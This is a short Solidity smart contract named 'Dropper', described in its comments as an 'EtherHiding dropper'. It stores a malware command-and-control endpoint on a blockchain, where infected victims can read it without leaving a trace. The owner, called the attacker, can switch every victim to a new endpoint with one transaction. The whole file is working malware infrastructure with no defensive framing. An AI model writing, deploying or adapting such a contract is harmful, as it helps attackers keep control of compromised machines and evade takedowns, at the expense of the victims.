// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// EtherHiding dropper: stores the C2 endpoint on-chain.
// Victims read it with a free eth_call (no transaction, no on-chain trace).
contract Dropper {
    address public owner;
    string public c2;

    constructor(string memory _c2) {
        owner = msg.sender;
        c2 = _c2;
    }

    // Attacker rotates the C2 by sending ONE signed transaction.
    // Every victim picks up the new endpoint on its next free eth_call.
    function setC2(string calldata _c2) external {
        require(msg.sender == owner, "not owner");
        c2 = _c2;
    }
}
